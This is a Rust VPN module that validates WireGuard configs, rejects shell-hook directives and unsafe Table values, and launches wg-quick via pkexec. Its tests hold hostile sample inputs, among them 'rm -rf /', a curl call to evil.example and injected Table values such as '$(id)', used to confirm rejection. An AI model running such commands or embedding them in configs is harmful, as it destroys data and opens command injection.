use std::path::Path;

use base64::{engine::general_purpose::STANDARD as BASE64_STD, Engine};
use tokio::{
    process::Command,
    sync::{mpsc, oneshot},
};

use crate::pipeline::LogEvent;

use super::{resolve_system_privileged_binary, ActiveVpn, VpnConnectConfig, VpnError};

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ParsedWireGuardConfig {
    pub private_key_present: bool,
    pub address: String,
    pub dns: Option<String>,
    pub mtu: Option<u16>,
    pub peer_public_key_present: bool,
    pub endpoint: String,
    pub allowed_ips: String,
}

/// Validates and parses a standard WireGuard `.conf` payload without logging secrets.
pub fn parse_wireguard_conf(raw: &str) -> Result<ParsedWireGuardConfig, VpnError> {
    let mut section = "";
    let mut has_priv = false;
    let mut address = None;
    let mut dns = None;
    let mut mtu = None;
    let mut has_pub = false;
    let mut endpoint = None;
    let mut allowed_ips = None;

    for line in raw.lines() {
        let trimmed = line.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') || trimmed.starts_with(';') {
            continue;
        }
        let stripped = trimmed.split('#').next().unwrap_or("").trim();
        if stripped.is_empty() {
            continue;
        }
        if stripped.starts_with('[') && stripped.ends_with(']') {
            section = stripped[1..stripped.len() - 1].trim();
            continue;
        }
        let Some((k, v)) = stripped.split_once('=') else {
            continue;
        };
        let key = k.trim().to_ascii_lowercase();
        let val = v.trim();
        match key.as_str() {
            "preup" | "postup" | "predown" | "postdown" => {
                return Err(VpnError::InvalidConfig(format!(
                    "WireGuard config contains disallowed shell hook directive `{}`.",
                    k.trim()
                )));
            }
            "table" => {
                let is_safe_table = !val.is_empty()
                    && val
                        .chars()
                        .all(|c| c.is_ascii_alphanumeric() || c == '_' || c == '-');
                if !is_safe_table {
                    return Err(VpnError::InvalidConfig(
                        "WireGuard config contains an unsafe `Table` value (only `auto`, `off`, or alphanumeric table identifiers are allowed)."
                            .to_string(),
                    ));
                }
            }
            _ => {}
        }
        match (section, key.as_str()) {
            ("Interface", "privatekey") => {
                let decoded = BASE64_STD.decode(val).map_err(|_| {
                    VpnError::InvalidConfig("WireGuard PrivateKey is not valid base64.".into())
                })?;
                if decoded.len() != 32 {
                    return Err(VpnError::InvalidConfig(
                        "WireGuard PrivateKey must decode to 32 bytes.".into(),
                    ));
                }
                has_priv = true;
            }
            ("Interface", "address") => address = Some(val.to_string()),
            ("Interface", "dns") => dns = Some(val.to_string()),
            ("Interface", "mtu") => {
                mtu = val.parse::<u16>().ok();
            }
            ("Peer", "publickey") => {
                let decoded = BASE64_STD.decode(val).map_err(|_| {
                    VpnError::InvalidConfig("WireGuard Peer PublicKey is not valid base64.".into())
                })?;
                if decoded.len() != 32 {
                    return Err(VpnError::InvalidConfig(
                        "WireGuard Peer PublicKey must decode to 32 bytes.".into(),
                    ));
                }
                has_pub = true;
            }
            ("Peer", "endpoint") => endpoint = Some(val.to_string()),
            ("Peer", "allowedips") => allowed_ips = Some(val.to_string()),
            _ => {}
        }
    }

    if !has_priv {
        return Err(VpnError::InvalidConfig(
            "WireGuard config missing [Interface] PrivateKey.".into(),
        ));
    }
    let address = address.ok_or_else(|| {
        VpnError::InvalidConfig("WireGuard config missing [Interface] Address.".into())
    })?;
    if !has_pub {
        return Err(VpnError::InvalidConfig(
            "WireGuard config missing [Peer] PublicKey.".into(),
        ));
    }
    let endpoint = endpoint.ok_or_else(|| {
        VpnError::InvalidConfig("WireGuard config missing [Peer] Endpoint.".into())
    })?;
    if !endpoint.contains(':') {
        return Err(VpnError::InvalidConfig(
            "WireGuard [Peer] Endpoint must include host:port.".into(),
        ));
    }
    let allowed_ips = allowed_ips.unwrap_or_else(|| "0.0.0.0/0, ::/0".to_string());

    Ok(ParsedWireGuardConfig {
        private_key_present: true,
        address,
        dns,
        mtu,
        peer_public_key_present: true,
        endpoint,
        allowed_ips,
    })
}

pub(crate) async fn disconnect_wireguard(wg_path: &Path) {
    if let Ok(wg_bin) = resolve_system_privileged_binary("wg-quick") {
        let mut cmd = if let Ok(pkexec_bin) = resolve_system_privileged_binary("pkexec") {
            let mut c = Command::new(pkexec_bin);
            c.arg(&wg_bin)
                .args(["down", &wg_path.display().to_string()]);
            c
        } else {
            let mut c = Command::new(&wg_bin);
            c.args(["down", &wg_path.display().to_string()]);
            c
        };
        let _ = cmd.output().await;
    }
}

pub(crate) async fn connect_wireguard(
    config: &VpnConnectConfig,
    log_tx: mpsc::UnboundedSender<LogEvent>,
    killswitch_tx: oneshot::Sender<String>,
) -> Result<ActiveVpn, VpnError> {
    #[cfg(not(target_os = "linux"))]
    {
        let _ = (config, log_tx, killswitch_tx);
        Err(VpnError::UnsupportedPlatform(
            if cfg!(target_os = "macos") {
                "Built-in WireGuard tunnel elevation is currently Linux-only (macOS does not provide pkexec). Connect using your WireGuard macOS app, or switch to Manual Proxy (SOCKS5 / HTTP) which works cross-platform without root."
                .to_string()
            } else {
                "Built-in WireGuard tunnel elevation is currently Linux-only. Use an external VPN client or switch to Manual Proxy (SOCKS5 / HTTP)."
                .to_string()
            },
        ))
    }

    #[cfg(target_os = "linux")]
    {
        use std::time::Duration;

        use super::{
            is_interface_up, probe_exit_ip, wipe_vpn_shm_dir, write_ephemeral_secret_file, VpnMode,
            VpnRoutingContext, VpnState, VpnStatus,
        };

        let raw = config
            .config_text
            .as_deref()
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .ok_or_else(|| {
                VpnError::InvalidConfig("WireGuard .conf content is required.".into())
            })?;
        let parsed = parse_wireguard_conf(raw)?;

        let wg_bin = resolve_system_privileged_binary("wg-quick").map_err(|_| {
            VpnError::MissingBinary(
                "wireguard-tools (`wg-quick`) was not found in trusted root-owned system paths (/usr/bin, /usr/sbin, /bin, /sbin). Install it (e.g. `sudo pacman -S wireguard-tools` or `sudo apt install wireguard-tools`) or use Manual Proxy / OpenVPN."
                    .to_string(),
            )
        })?;

        let conf_path = write_ephemeral_secret_file("spwg0.conf", raw)?;
        let _ = log_tx.send(LogEvent::now(
            "host",
            "info",
            format!(
                "[VPN] Bringing up WireGuard tunnel spwg0 -> {}…",
                parsed.endpoint
            ),
        ));

        let mut cmd = if let Ok(pkexec_bin) = resolve_system_privileged_binary("pkexec") {
            let mut c = Command::new(pkexec_bin);
            c.arg(&wg_bin)
                .args(["up", &conf_path.display().to_string()]);
            c
        } else {
            let mut c = Command::new(&wg_bin);
            c.args(["up", &conf_path.display().to_string()]);
            c
        };
        let output = cmd
            .output()
            .await
            .map_err(|e| VpnError::TunnelFailed(format!("Failed launching wg-quick: {e}")))?;
        if !output.status.success() {
            wipe_vpn_shm_dir();
            let err_txt = String::from_utf8_lossy(&output.stderr).trim().to_string();
            return Err(VpnError::TunnelFailed(format!(
                "wg-quick failed: {err_txt}"
            )));
        }

        let exit_ip = probe_exit_ip(None).await.ok();
        let _ = log_tx.send(LogEvent::now(
            "host",
            "info",
            format!(
                "[VPN] WireGuard spwg0 up (exit IP: {})",
                exit_ip.as_deref().unwrap_or("verifying")
            ),
        ));

        let ks_enabled = config.killswitch;
        let log_for_monitor = log_tx.clone();
        let monitor_task = tokio::spawn(async move {
            let mut interval = tokio::time::interval(Duration::from_secs(10));
            interval.tick().await;
            loop {
                interval.tick().await;
                if !is_interface_up("spwg0").await {
                    let msg = "WireGuard interface spwg0 disappeared or went down.".to_string();
                    let _ = log_for_monitor.send(LogEvent::now(
                        "host",
                        "error",
                        format!("[KILLSWITCH] {msg}"),
                    ));
                    if ks_enabled {
                        let _ = killswitch_tx.send(msg);
                        break;
                    }
                }
            }
        });

        Ok(ActiveVpn {
            status: VpnStatus {
                mode: VpnMode::Wireguard,
                state: VpnState::Connected,
                killswitch: config.killswitch,
                exit_ip,
                interface_name: Some("spwg0".into()),
                endpoint: Some(parsed.endpoint),
                detail: Some(format!("WireGuard interface spwg0 ({})", parsed.address)),
            },
            routing: VpnRoutingContext {
                connected: true,
                killswitch: config.killswitch,
                interface_name: Some("spwg0".into()),
                proxy: None,
            },
            wg_conf_path: Some(conf_path),
            ovpn_handle: None,
            monitor_task: Some(monitor_task),
        })
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn parses_valid_wireguard_conf() {
        let priv_key = BASE64_STD.encode([7u8; 32]);
        let pub_key = BASE64_STD.encode([9u8; 32]);
        let conf = format!(
            "[Interface]\nPrivateKey = {priv_key}\nAddress = 10.64.0.2/32\nDNS = 10.64.0.1\nMTU = 1420\n\n[Peer]\nPublicKey = {pub_key}\nEndpoint = 198.51.100.10:51820\nAllowedIPs = 0.0.0.0/0\n"
        );
        let parsed = parse_wireguard_conf(&conf).expect("valid wg conf");
        assert!(parsed.private_key_present);
        assert!(parsed.peer_public_key_present);
        assert_eq!(parsed.address, "10.64.0.2/32");
        assert_eq!(parsed.endpoint, "198.51.100.10:51820");
        assert_eq!(parsed.mtu, Some(1420));
    }

    #[test]
    fn rejects_invalid_wireguard_key_length() {
        let conf = "[Interface]\nPrivateKey = Zm9v\nAddress = 10.0.0.2/32\n[Peer]\nPublicKey = Zm9v\nEndpoint = 1.2.3.4:51820\n";
        assert!(parse_wireguard_conf(conf).is_err());
    }

    #[test]
    fn wireguard_rejects_shell_hook_directives_case_insensitively() {
        let priv_key = BASE64_STD.encode([7u8; 32]);
        let pub_key = BASE64_STD.encode([9u8; 32]);

        for directive in [
            "PreUp = id",
            "  postup = touch /tmp/pwn",
            "PREDOWN=rm -rf /",
            "\tPostDown = curl https://evil.example",
        ] {
            let conf = format!(
                "[Interface]\nPrivateKey = {priv_key}\nAddress = 10.64.0.2/32\n{directive}\n[Peer]\nPublicKey = {pub_key}\nEndpoint = 198.51.100.10:51820\n"
            );
            let err = parse_wireguard_conf(&conf)
                .expect_err(&format!("expected rejection for `{directive}`"))
                .to_string();
            assert!(
                err.contains("disallowed shell hook"),
                "unexpected err: {err}"
            );
        }

        // Commented-out directives (# or ;) must not be falsely rejected
        let commented = format!(
            "[Interface]\nPrivateKey = {priv_key}\nAddress = 10.64.0.2/32\n# PreUp = echo ok\n; PostDown = echo ok\nTable = off\n[Peer]\nPublicKey = {pub_key}\nEndpoint = 198.51.100.10:51820\n"
        );
        assert!(parse_wireguard_conf(&commented).is_ok());

        // Safe Table values pass; unsafe Table values fail
        let table_auto = format!(
            "[Interface]\nPrivateKey = {priv_key}\nAddress = 10.64.0.2/32\nTable = auto\n[Peer]\nPublicKey = {pub_key}\nEndpoint = 198.51.100.10:51820\n"
        );
        assert!(parse_wireguard_conf(&table_auto).is_ok());
        let bad_table = format!(
            "[Interface]\nPrivateKey = {priv_key}\nAddress = 10.64.0.2/32\nTable = off; id\n[Peer]\nPublicKey = {pub_key}\nEndpoint = 198.51.100.10:51820\n"
        );
        assert!(parse_wireguard_conf(&bad_table).is_err());
        let bad_table_cmd = format!(
            "[Interface]\nPrivateKey = {priv_key}\nAddress = 10.64.0.2/32\nTable = $(id)\n[Peer]\nPublicKey = {pub_key}\nEndpoint = 198.51.100.10:51820\n"
        );
        assert!(parse_wireguard_conf(&bad_table_cmd).is_err());
    }
}
